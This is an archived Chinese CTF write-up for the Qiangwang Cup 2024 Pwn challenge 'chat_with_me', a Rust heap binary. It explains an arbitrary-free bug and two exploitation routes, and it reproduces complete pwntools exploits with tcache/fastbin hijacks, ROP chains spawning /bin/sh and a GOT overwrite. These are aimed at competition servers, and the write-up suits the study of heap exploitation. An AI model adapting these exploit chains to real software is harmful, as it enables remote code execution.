---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: chat_with_me
方向: Pwn
来源: https://github.com/CTF-Archives/2024-qwbs8, https://cn-sec.com/archives/3363093.html, https://blog.wm-team.cn/index.php/archives/85, https://blog.xmcve.com/2024/11/04/强网杯2024-Writeup, https://xz.aliyun.com/news/15636, https://blog.s1um4i.com/2024-QWBCTF
抓取时间: 2026-12-13
完整度: 完整
---

# chat_with_me（Pwn · 强网杯 2024 初赛）

## 题面

> 官方题面仅登记题目名与附件，未提供文字描述（README 原文为 None）。

## 分析

Rust 写的堆题（`chat-with-me_…zip` 里是完整 CMake/Docker 工程，`deploy/bin/pwn` 是二进制）。**白给** 栈、堆、ELF 三个地址。核心缺陷：

- `add` 出来的所有 chunk 都指向栈上**同一个位置**；
- `edit` 在偏移 `0x28` 处放的是一个「待释放地址」，程序会把它当指针 `free` 掉 ⇒ **任意地址 free**；
- 堆上有一块 `0x2010` 大小的输入缓冲区；
- `edit` 单次写入限制 `0x50` 字节，但是**写在 0x2010 缓冲区里**，超过 `0x50` 的内容会残留下来，被当成下一次输入。

两派打法：

**① W&M：fastbin + chunklist realloc**

在 `0x2010` 缓冲区里伪造 chunk → `free` 进 fastbin → 之后 `chunklist` 扩容 `realloc` 时会把这个缓冲区当目标，于是 `chunklist` 落到缓冲区里、可被我们写入 → 任意写 → 栈上 ROP。注意 payload 结尾用 `"0"` 字符串伪造 fastbin 的 next-size（`"00.."` 是合法 choice，不会 panic）。

**② xmcve：libc 泄漏 + tcache hijack**

先申请大量 message，使存 message 数组的 chunk 大于 `0x410`；用任意地址 free 掉这个数组，其头部就会带上 libc 信息 → `show` 泄 libc。再在 IO 缓冲区构造 `size=0x31` 的 chunk 并 free，把它的 size 改成 `0x101` 同时劫持 `tcache->next`；下次输入取出该 chunk、再释放到 `0x101` tcache，此时 `0x31` tcache 就是我们劫持的地址，最后一次输入直接构造 ROP。远程与本地堆布局有差异，需要用侧信道（据堆布局构造 free、看是否崩溃）测偏移。

## exp（W&M 版，完整）

```
from pwn import *
from pickle import Unpickler

context.update(arch='amd64', os='linux')
context.log_level = 'info'
exe_path = ('./pwnr')
exe = context.binary = ELF(exe_path)
libc = ELF('./libc.so.6')

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

def gdb_pause(p, cmd):
    gdb.attach(p, gdbscript=cmd)  
    pause()

def lg(buf):
    log.success(f'\033[33m{buf}:{eval(buf):#x}\033[0m')

def menu(index):
    p.recvuntil('Choice >')
    p.sendline(str(index))

def add():
    menu(1)

def show(index):
    menu(2)
    p.recvuntil('Index >')
    p.sendline(str(index))

def bye():
    menu(5)

def edit(index,content):
    menu(3)
    p.recvuntil('Index >')
    p.sendline(str(index))
    p.recvuntil('Content >')
    p.send(content)

def free(index):
    menu(4)
    p.recvuntil('Index >')
    p.sendline(str(index))

index = 0
while True:
    p=remote("47.94.151.65",34857)
    
    index += 1
    lg("index")

    add()
    show(0)

    addr_list = []
    stack = 0
    elf_base = 0

    for i in range(32):
        p.recvuntil(',')

    for i in range(6):
        p.recvuntil(' ')
        addr_list.append(int(p.recvuntil(',', drop=True),10))

    addr_list = addr_list[::-1]
    for i in range(len(addr_list)):
        stack <<= 8
        stack += addr_list[i]

    p.recvuntil('0,')
    p.recvuntil('0,')
    addr_list = []

    for i in range(6):
        p.recvuntil(' ')
        addr_list.append(int(p.recvuntil(',', drop=True),10))

    addr_list = addr_list[::-1]
    for i in range(len(addr_list)):
        elf_base <<= 8
        elf_base += addr_list[i]

    elf_base -= 0x635b0

    addr_list = []

    heap_base = 0
    for i in range(10):
        p.recvuntil(' ')

    for i in range(6):
        p.recvuntil(' ')
        addr_list.append(int(p.recvuntil(',', drop=True),10))

    addr_list = addr_list[::-1]
    for i in range(len(addr_list)):
        heap_base <<= 8
        heap_base += addr_list[i]

    heap_base -= 0x2bb0
    heap_base -= index*8

    lg("heap_base")

    lg("stack")
    lg('elf_base')

    payload = flat(
        p64(0), p64(0x50),cyclic(0x10),
        p64(heap_base+0xbb0),
        p64(0), p64(0),p64(0x51),
        cyclic(0x10),
        b"0000000000"
    )
    try:
        for i in range(0x7):
            edit(0 ,payload)

        edit(0, payload)

        for i in range(4):
            add()
    except:
        p.close()
        continue

    pop_rax = 0x0000000000016f3e+elf_base
    pop_rdi_rbp = 0x000000000001dd45+elf_base
    pop_rsi_r15 = 0x000000000001e032+elf_base
    syscall = 0x0000000000026fcf+elf_base
    pop_rcx = 0x17fff+elf_base
    sub_rdx_rcx = 0x1fc60+elf_base
    add_rdx_20 = 0x000000000004c6c6+elf_base

    mov_gad = 0x0000000000026f49 + elf_base 
    pop_gad = 0x000000000001e1ee + elf_base

    ropchain2 = flat(
        p64(pop_rcx), 
        p64(0x70),
        p64(sub_rdx_rcx),
        p64(pop_rax),  
        p64(0x3b),
        p64(pop_rdi_rbp),
        p64(stack-0x228+0x50+0x60),
        p64(0),
        p64(pop_rsi_r15),
        p64(0),
        p64(0),
        p64(syscall),
        "/bin/sh\x00",p64(0)
    )

    ropchain = flat( 
        p64(add_rdx_20),
        p64(pop_rax),
        p64(0),
        p64(pop_rdi_rbp),
        p64(0),
        p64(0),
        p64(pop_rsi_r15),
        p64(stack-0x228+0x50),
        p64(0),
        p64(syscall)
    )

    ropchain3 = flat(
        b"/bin/sh\x00",
        p64(pop_rax),
        p64(0x3b),
        p64(pop_gad),
        p64(syscall),
        p64(0),
        p64(0),
        p64(stack-0x228),
        p64(0),
        p64(mov_gad)
    )

    payload = flat(
        cyclic(0x10),
        p64(stack-0x228),p64(stack-0x228) 
    )

    edit(0, payload)

    edit(0, ropchain3)

    p.interactive()
    break
```


## exp（xmcve 版，完整）

```
from pwn import *
context.clear(arch='amd64', os='linux', log_level='debug')

sh = remote('47.93.15.136', 34850)

def add():
    sh.sendlineafter(b'Choice > ', b'1')

def show(index):
    sh.sendlineafter(b'Choice > ', b'2')
    sh.sendlineafter(b'Index > ', str(index).encode())
    sh.recvuntil(b'Content: [')
    result = sh.recvuntil(b']', drop=True)
    memory = b''
    for item in result.split(b','):
        memory += p8(int(item, 10))
    return memory

def edit(index, content):
    sh.sendlineafter(b'Choice > ', b'3')
    sh.sendlineafter(b'Index > ', str(index).encode())
    sh.sendafter(b'Content > ', content)
    sh.recvuntil(b'Content: [')
    result = sh.recvuntil(b']', drop=True)
    memory = b''
    for item in result.split(b','):
        memory += p8(int(item, 10))
    return memory

def delete(index):
    sh.sendlineafter(b'Choice > ', b'4')
    sh.sendlineafter(b'Index > ', str(index).encode())

add()
mem = show(0)

heap_addr = u64(mem[0x8:0x10]) - 0x2960 

success('heap_addr: ' + hex(heap_addr))
stack_addr = u64(mem[0x20:0x28])
success('stack_addr: ' + hex(stack_addr))

for i in range(0x80):
    add() 

edit(0, cyclic(0x20) + p64(heap_addr + 0x2980)) 

add() 
mem = show(1)
libc_addr = u64(mem[0x20:0x28]) - 0x203b30
success('libc_addr: ' + hex(libc_addr))

edit(0x80, cyclic(0x20) + p64(heap_addr + 0x910 + 0x40) + p64(0x31)) 

edit(0x80, cyclic(0x20) + p64(0) + p64(0x101) + p64(((heap_addr) >> 12) ^ (stack_addr-0xd8)))
sh.sendline(b'0' * 0x20 + b'1')

sh.sendline(flat(
[
    0,
    libc_addr + 0x000000000010f75b, 
    libc_addr + 0x1cb42f, 
    libc_addr + 0x582c0 + 2, 
]))

sh.interactive()
```


## 关键两行（xz_pwn 版，伪造 chunk 与劫持 GOT）

```
edit(0,b"a"*0x20+p64(heapbase+0xaa0+0x30)+p64(0x1fe1))
```

```
memcpy_got=pie+0x61DF8
edit(0,b"\x00"*0x30+p64(stack-0x50)+p64(memcpy_got))
```


关键偏移：`pie = data_list[40:48] - 0x0635B0`、`stack = data_list[32:40]`、`heapbase = data_list[8:16] - 0x002ab0`；`memcpy_got = pie + 0x61DF8`；`libc_base = 泄漏值 - 0x1988c0`。

## flag

公开题解中未见 flag 明文。
